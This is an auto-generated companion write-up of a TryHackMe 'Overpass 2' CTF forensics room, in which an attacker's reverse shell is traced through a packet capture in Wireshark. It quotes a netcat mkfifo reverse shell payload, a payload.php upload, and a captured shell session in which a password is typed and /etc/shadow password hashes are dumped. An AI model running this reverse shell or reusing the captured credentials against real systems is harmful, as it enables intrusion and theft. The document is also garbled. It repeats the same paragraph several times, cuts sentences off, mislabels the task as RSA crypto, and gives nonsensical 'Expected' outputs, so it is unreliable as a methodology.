# Foresics

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A26035979F87446A`
> Repository: Adamkadaban/CTFs
> Original path: 3.Boxes/TryHackMe/Overpass 2 - Hacked/README.md
> Source: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Overpass%202%20-%20Hacked/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Opening the file in Wireshark, we can extract HTTP objects in File > Export Objects > HTTP Here, we see that one of the uploaded objects was called upload.php Doing a string search for this in Wireshark, we can see a POST request with the URI /developement/upload.php The URL used to upload the revshell is /development/ We can also cat upload.php to see the payload: The payload was exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 4242 >/tmp/f") To get the password, we can do a string search for "password" Packet # 100 (In TCP stream 3) looks like it has the reverse shell history. We can right click on any of these packets and select Follow > TCP Stream to see this:

## Concept

Opening the file in Wireshark, we can extract HTTP objects in File > Export Objects > HTTP Here, we see that one of the uploaded objects was called upload.php Doing a string search for this in Wireshark, we can see a POST request with the URI /developement/upload.php The URL used to upload the revshell is /development/ We can also cat upload.php to see the payload: The payload was exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 4242 >/tmp/f") To get the password, we can do a string search for "password" Packet # 100 (In TCP stream 3) looks like it has the reverse shell history. We can right click on any of these packets and select Follow > TCP Stream to see this:

## Objective

Reproduce the documented solution for Foresics and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- wireshark
- wireshark (command 2)
- nmap

## Tools

nmap, netcat, python, file, wireshark, hashcat, john, git

## Phases

### analysis: wireshark

Opening the file in Wireshark, we can extract HTTP objects in File > Export Objects > HTTP Here, we see that one of the uploaded objects was called upload.php Doing a string search for this in Wireshark, we can see a POST request with the URI /developement/upload.php The URL used to upload the revshell is /development/ We can also cat upload.php to see the payload: The payload was exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 4242 >/tmp/f") To get the password, we c

```php
-----------------------------1809049028579987031515260006

Content-Disposition: form-data; name="fileToUpload"; filename="payload.php"

Content-Type: application/x-php

&1|nc {target_ip} 4242 >/tmp/f")?>

-----------------------------1809049028579987031515260006

Content-Disposition: form-data; name="submit"

Upload File

-----------------------------1809049028579987031515260006--
```

**Expected:** we see that one of the uploaded objects was called upload.

### analysis: wireshark (command 2)

Opening the file in Wireshark, we can extract HTTP objects in File > Export Objects > HTTP Here, we see that one of the uploaded objects was called upload.php Doing a string search for this in Wireshark, we can see a POST request with the URI /developement/upload.php The URL used to upload the revshell is /development/ We can also cat upload.php to see the payload: The payload was exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {target_ip} 4242 >/tmp/f") To get the password, we c

```bash
/bin/sh: 0: can't access tty; job control turned off
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
python3 -c 'import pty;pty.spawn("/bin/bash")'
www-data@overpass-production:/var/www/html/development/uploads$ ls -lAh
ls -lAh
total 8.0K
-rw-r--r-- 1 www-data www-data 51 Jul 21 17:48 .overpass
-rw-r--r-- 1 www-data www-data 99 Jul 21 20:34 payload.php
www-data@overpass-production:/var/www/html/development/uploads$ cat .overpass
cat .overpass
,LQ?2>6QiQ$JDE6>Q[QA2DDQiQH96?6G6C?@E62CE:?DE2?EQN.www-data@overpass-production:/var/www/html/development/uploads$ su james
su james
Password: <REDACTED_SECRET>

james@overpass-production:/var/www/html/development/uploads$ cd ~
cd ~
james@overpass-production:~$ sudo -l]
sudo -l]
sudo: invalid option -- ']'
usage: sudo -h | -K | -k | -V
usage: sudo -v [-AknS] [-g group] [-h host] [-p prompt] [-u user]
usage: sudo -l [-AknS] [-g group] [-h host] [-p prompt] [-U user] [-u user]
            [command]
usage: sudo [-AbEHknPS] [-r role] [-t type] [-C num] [-g group] [-h host] [-p
            prompt] [-T timeout] [-u user] [VAR=value] [-i|-s] []
usage: sudo -e [-AknS] [-r role] [-t type] [-C num] [-g group] [-h host] [-p
            prompt] [-T timeout] [-u user] file ...
james@overpass-production:~$ sudo -l
sudo -l
[sudo] password for james: whenevernoteartinstant

Matching Defaults entries for james on overpass-production:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User james may run the following commands on overpass-production:
    (ALL : ALL) ALL
james@overpass-production:~$ sudo cat /etc/shadow
sudo cat /etc/shadow
root:*:18295:0:99999:7:::
daemon:*:18295:0:99999:7:::
bin:*:18295:0:99999:7:::
sys:*:18295:0:99999:7:::
sync:*:18295:0:99999:7:::
games:*:18295:0:99999:7:::
man:*:18295:0:99999:7:::
lp:*:18295:0:99999:7:::
mail:*:18295:0:99999:7:::
news:*:18295:0:99999:7:::
uucp:*:18295:0:99999:7:::
proxy:*:18295:0:99999:7:::
www-data:*:18295:0:99999:7:::
backup:*:18295:0:99999:7:::
list:*:18295:0:99999:7:::
irc:*:18295:0:99999:7:::
gnats:*:18295:0:99999:7:::
nobody:*:18295:0:99999:7:::
systemd-network:*:18295:0:99999:7:::
systemd-resolve:*:18295:0:99999:7:::
syslog:*:18295:0:99999:7:::
messagebus:*:18295:0:99999:7:::
_apt:*:18295:0:99999:7:::
lxd:*:18295:0:99999:7:::
uuidd:*:18295:0:99999:7:::
dnsmasq:*:18295:0:99999:7:::
landscape:*:18295:0:99999:7:::
pollinate:*:18295:0:99999:7:::
sshd:*:18464:0:99999:7:::
james:$6$7GS5e.yv$HqIH5MthpGWpczr3MnwDHlED8gbVSHt7ma8yxzBM8LuBReDV5e1Pu/VuRskugt1Ckul/SKGX.5PyMpzAYo3Cg/:18464:0:99999:7:::
paradox:$6$oRXQu43X$WaAj3Z/4sEPV1mJdHsyJkIZm1rjjnNxrY5c8GElJIjG7u36xSgMGwKA2woDIFudtyqY37YCyukiHJPhi4IU7H0:18464:0:99999:7:::
szymex:$6$B.EnuXiO$f/u00HosZIO3UQCEJplazoQtH8WJjSX/ooBjwmYfEOTcqCAlMjeFIgYWqR5Aj2vsfRyf6x1wXxKitcPUjcXlX/:18464:0:99999:7:::
bee:$6$.SqHrp6z$B4rWPi0Hkj0gbQMFujz1KHVs9VrSFu7AU9CxWrZV7GzH05tYPL1xRzUJlFHbyp0K9TAeY1M6niFseB9VLBWSo0:18464:0:99999:7:::
muirland:$6$SWybS8
```

**Expected:** we see that one of the uploaded objects was called upload.

### analysis: nmap

nmap -sC -sV {target_ip} -oN init.nmap

**Expected:** Starting Nmap 7.91 ( https://nmap.org ) at 2021-07-08 21:08 EDT
Nmap scan report for {target_ip}
Host is up (0.15s latency).
Not shown: 997 closed ports
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 e4:3a:be:ed:ff:a7:02:d2:6a:d6:d0:bb:7f:38:5e:cb (RSA)
|   256 fc:6f:22:c2:13:4f:9c:62:4f:90:c9:3a:7e:77:d6:d4 (ECDSA)
|_  256 15:fd:40:0a:65:59:a9:b5:0e:57:1b:23:0a:96:63:05 (ED25519)
80/tcp   open  http    Apache httpd 2.4.29 ((Ubuntu))
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: LOL Hacked
2222/tcp open  ssh     OpenSSH 8.2p1 Debian 4 (protocol 2.0)
| ssh-hostkey: 
|_  2048 a2:a6:d2:18:79:e3:b0:20:a2:4f:aa:b6:ac:2e:6b:f2 (RSA)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 47.10 seconds

## Source

- Repository: `Adamkadaban/CTFs`
- Path: `3.Boxes/TryHackMe/Overpass 2 - Hacked/README.md`
- Commit: `ea683463e77d8867fb31dae4cb4fa6dd3da68852`
- URL: https://github.com/Adamkadaban/CTFs/blob/ea683463e77d8867fb31dae4cb4fa6dd3da68852/3.Boxes/TryHackMe/Overpass%202%20-%20Hacked/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
